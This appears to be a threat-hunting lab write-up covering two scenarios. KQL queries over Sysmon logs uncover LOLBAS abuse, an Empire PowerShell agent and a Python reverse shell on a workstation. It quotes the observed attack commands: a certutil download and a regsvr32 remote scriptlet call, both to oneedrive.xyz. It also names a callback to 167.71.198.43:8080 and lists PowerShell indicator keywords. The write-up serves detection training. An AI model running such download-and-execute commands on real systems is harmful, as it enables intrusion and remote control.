## Hunt Scenario 4 - Execution via Command-Line Tools and LOLBAS

### Objective

Detect malicious command execution activity using native Windows utilities and scripting engines following initial compromise.

### Data Source

| Source | Index |
| :--- | :--- |
| Sysmon Process Creation | `winlogbeat-*` |
| Sysmon Network Connections | `winlogbeat-*` |
| Event IDs | `1`, `3`, `4104` |
| Date Investigated | `2023-07-03` |

---

### Investigation Part 1 - Suspicious Command-Line Activity

#### Hunting Hypothesis

An attacker may have leveraged PowerShell or Command Prompt to download, execute, or manage malicious payloads after gaining initial access.

#### Query

```text
host.name: WKSTN-* AND winlog.event_id: 1 AND process.name: (cmd.exe OR powershell.exe)
```

#### Fields Reviewed

- `winlog.computer_name`
- `user.name`
- `process.parent.command_line`
- `process.command_line`

#### Findings

Among 104 process creation events, a notable execution chain was identified.

**Example:**

```text
Parent Process: C:\Windows\Temp\installer.exe
Child Process:  cmd.exe
```

The use of an executable located in `C:\Windows\Temp\` is suspicious because attackers frequently store downloaded payloads within temporary directories before execution.

#### Analysis

This finding correlates with previous investigations where `certutil.exe` downloaded `installer.exe` into `C:\Windows\Temp\`.

This is strong evidence that the downloaded file was executed successfully.

---

### Investigation Part 2 - PowerShell Script Block Logging

#### Query

```text
host.name: WKSTN-* AND winlog.event_id: 4104
```

#### Fields Reviewed

- `winlog.computer_name`
- `winlog.user.name`
- `powershell.file.script_block_text`

#### Findings

After filtering repetitive administrative events such as `Set-StrictMode`, several suspicious PowerShell executions became visible.

One particularly important artifact was identified:

```text
Invoke-Empire
```

#### Why This Matters

Empire is a well-known post-exploitation command-and-control framework.

Presence of `Invoke-Empire` strongly suggests:
- malicious PowerShell execution;
- remote operator control;
- post-compromise activity;
- deployment of an Empire agent.

#### Evidence

![Finding Potential Malicious Scripts](built-in-system-tools-finding-potential-malicious-scripts.jpg)

#### Threat Hunting Notes

PowerShell strings commonly associated with malicious activity include:

```text
Invoke
IEX
-EncodedCommand
-enc
-bypass
-nop
WebRequest
Download
```

These indicators should always be validated within their execution context before concluding malicious intent.

---

### Investigation Part 3 - LOLBAS Abuse

#### Hunting Hypothesis

Threat actors may abuse trusted Windows binaries to evade detection and execute malicious payloads.

#### Query

```text
host.name: WKSTN-* AND winlog.event_id: (1 OR 3)
AND (
  process.name: (mshta.exe OR certutil.exe OR regsvr32.exe)
  OR process.parent.name: (mshta.exe OR certutil.exe OR regsvr32.exe)
)
```

#### Fields Reviewed

- `winlog.computer_name`
- `user.name`
- `process.parent.command_line`
- `process.name`
- `process.command_line`
- `destination.ip`

---

### Certutil Investigation

#### Findings

**Observed command:**

```text
certutil -urlcache -split -f http://www.oneedrive.xyz/321c3cf/installer.exe C:\Windows\Temp\installer.exe
```

#### Analysis

The command downloads an executable from an external domain and stores it locally:
- **Downloaded Payload:** `installer.exe`
- **Destination:** `C:\Windows\Temp\`

This payload later appears in process execution events.

---

### Regsvr32 Investigation

#### Findings

**Observed command:**

```text
regsvr32 /s /n /u /i:http://www.oneedrive.xyz/321c3cf/teams.sct scrobj.dll
```

#### Analysis

This activity demonstrates remote script execution using Squiblydoo (`Regsvr32` abuse).

Additional child process spawned:

```text
powershell.exe
```

with a heavily encoded command.

This behaviour is highly suspicious and commonly seen in malware delivery chains.

---

### Mshta Investigation

#### Findings

The investigation revealed:

```text
mshta.exe
```

spawning encoded PowerShell commands.

#### Analysis

Mshta is frequently abused to execute:
- HTA payloads
- malicious scripts
- staged malware

while bypassing conventional application controls.

#### Evidence

![Built-in System Tools Listing](built-in-system-tools-listing.jpg)

---

### Correlation With Previous Findings

The execution activity directly correlates with artifacts discovered during Initial Access hunting.

#### Previous Findings

| Host | Initial Access Artifact |
| :--- | :--- |
| `WKSTN-1` | `microsoft.hta` |
| `WKSTN-1` | `chrome.exe` |
| `WKSTN-2` | `update.exe` |
| `WKSTN-2` | `update.lnk` |

#### Current Findings

| Host | Execution Evidence |
| :--- | :--- |
| `WKSTN-1` | `Invoke-Empire` |
| `WKSTN-1` | `certutil` download |
| `WKSTN-1` | `regsvr32` remote script |
| `WKSTN-1` | `mshta` execution |
| `WKSTN-1` | `installer.exe` spawning `cmd.exe` |

---

### MITRE ATT&CK Mapping

| Tactic | Technique | ID |
| :--- | :--- | :--- |
| Execution | Command and Scripting Interpreter: PowerShell | `T1059.001` |
| Execution | Command and Scripting Interpreter: Windows Command Shell | `T1059.003` |
| Defense Evasion | Signed Binary Proxy Execution: Regsvr32 | `T1218.010` |
| Defense Evasion | System Binary Proxy Execution: Mshta | `T1218.005` |
| Defense Evasion | Ingress Tool Transfer (Certutil) | `T1105` |
| Command and Control | Empire Framework Activity | `T1587` |

---

### Threat Hunter Assessment

The investigation confirmed multiple execution techniques consistent with post-compromise activity.

Evidence indicates that the attacker abused several native Windows utilities, including **certutil.exe**, **regsvr32.exe**, and **mshta.exe**, to download and execute malicious payloads while minimizing detection opportunities.

The discovery of **Invoke-Empire** further suggests that a command-and-control framework was successfully deployed on **WKSTN-1**, providing the adversary with persistent remote access capabilities.

The attack chain now appears to be:

```text
   Phishing / Malicious Download
                 │
                 ▼
        Downloaded Payload
          (installer.exe)
                 │
                 ▼
         Certutil Download
                 │
                 ▼
    Regsvr32 / Mshta Execution
                 │
                 ▼
        Encoded PowerShell
                 │
                 ▼
           Empire Agent
                 │
                 ▼
      Remote Control of Host
```

---

## Hunt Scenario 5 - Execution via Scripting and Programming Tools

### Objective

Identify malicious use of scripting and programming languages to execute remote commands and establish attacker control over compromised systems.

### Data Source

| Source | Index |
| :--- | :--- |
| Sysmon Process Creation | `winlogbeat-*` |
| Sysmon Network Connections | `winlogbeat-*` |
| Event IDs | `1`, `3` |
| Date Investigated | `2023-07-03` |

---

### Hunting Hypothesis

An attacker may have abused scripting or programming runtimes such as Python, PHP, or NodeJS to execute commands and establish command-and-control communications.

---

### Investigation Query

```text
host.name: WKSTN-* AND winlog.event_id: (1 OR 3)
AND (
  process.name: (*python* OR *php* OR *nodejs*)
  OR process.parent.name: (*python* OR *php* OR *nodejs*)
)
```

#### Fields Reviewed

- `winlog.computer_name`
- `user.name`
- `process.parent.command_line`
- `process.name`
- `process.command_line`
- `destination.ip`
- `destination.port`

---

### Initial Findings

The investigation revealed several executions involving:
- **Process:** `python3.11.exe`
- **Host:** `WKSTN-1.threathunting.thm`
- **User:** `clifford.miller`

---

### Suspicious Activity Identified

#### Python Executing a Script

**Observed command:**

```text
python3 C:\Windows\Tasks\dev.py
```

The script was executed from `C:\Windows\Tasks\`, which is an unusual location for legitimate Python development activity.

#### Python Spawning `cmd.exe`

**Process relationship observed:**

```text
   python3.11.exe
          │
          ▼
       cmd.exe
```

This behavior indicates that the Python script is invoking operating system commands.

**Observed examples:**

```text
cmd /c hostname
cmd /c whoami
cmd /c dir C:\Users
cmd /c pwd
powershell ls
powershell pwd
```

#### Evidence

![Discover Malicious Payload](usage-of-command-line-tools-discover-malicious-payload.jpg)

**Analysis:**

These commands closely resemble reconnaissance actions typically executed by an attacker after obtaining access.

The objective is likely to identify:
- current user context;
- hostname;
- available user profiles;
- current directory structure;
- system environment.

---

### Network Activity Analysis

In addition to process execution, Python initiated an outbound connection to:

```text
167.71.198.43:8080
```

This finding is particularly important.

#### Correlation

Recall that:
- **SSH Brute Force:** Source IP `167.71.198.43`
- **WEB01 Exploitation:** Source IP `167.71.198.43`
- **Python Reverse Shell:** Destination IP `167.71.198.43` on Port `8080`

The same infrastructure appears repeatedly across multiple attack scenarios.

---

### Reverse Shell Investigation

To validate the behaviour, the spawned CMD process was investigated.

**KQL Query:**

```text
host.name: WKSTN-* AND winlog.event_id: (1 OR 3) AND process.parent.pid: 1832
```

#### Findings

The child processes generated by PID `1832` revealed continuing command execution activity.

**Execution chain:**

```text
           dev.py
             │
             ▼
       python3.11.exe
             │
             ▼
          cmd.exe
             │
             ▼
      System Commands
             │
             ▼
   Network Communication
    167.71.198.43:8080
```

This behavior strongly indicates a reverse shell implementation.

#### Why This Is Significant

A typical reverse shell:
1. Connects back to an attacker-controlled server.
2. Waits for incoming commands.
3. Executes commands through `cmd.exe`.
4. Returns output to the attacker.

The observed telemetry matches this workflow.

---

### Evidence of Command and Control

**Indicators observed:**

| Artifact | Observation |
| :--- | :--- |
| Python script | `dev.py` |
| Execution engine | `python3.11.exe` |
| Child process | `cmd.exe` |
| External connection | `167.71.198.43` |
| External port | `8080` |
| Commands executed | `whoami`, `hostname`, `dir`, `pwd` |

---

### MITRE ATT&CK Mapping

| Tactic | Technique | ID |
| :--- | :--- | :--- |
| Execution | Command and Scripting Interpreter: Python | `T1059.006` |
| Execution | Windows Command Shell | `T1059.003` |
| Discovery | System Owner/User Discovery | `T1033` |
| Discovery | File and Directory Discovery | `T1083` |
| Discovery | System Information Discovery | `T1082` |
| Command and Control | Non-Application Layer Protocol | `T1095` |

---

### Attack Timeline Update

At this stage of the investigation, the full attack chain becomes clear:

```text
167.71.198.43
      │
      ├── SSH Brute Force ───────────▶ JUMPHOST
      │
      ├── Gobuster Enumeration ──────▶ WEB01
      │      └── Gila RCE Exploitation
      │
      └── Phishing / Malware Delivery
             └── LOLBAS Execution (certutil / regsvr32 / mshta)
                    └── Empire PowerShell Agent
                           └── Python Reverse Shell (dev.py)
                                  │
                                  ▼
                         WKSTN-1 Compromised
```

---

### Threat Hunter Assessment

The investigation identified a malicious Python script (`dev.py`) executing from the Windows Tasks directory. The script spawned `cmd.exe`, executed reconnaissance commands, and established outbound communications with **167.71.198.43:8080**.

Combined with previous findings involving phishing, LOLBAS abuse, and Empire-related PowerShell execution, the evidence strongly suggests that **WKSTN-1 is fully compromised and under active attacker control through a reverse shell mechanism**.
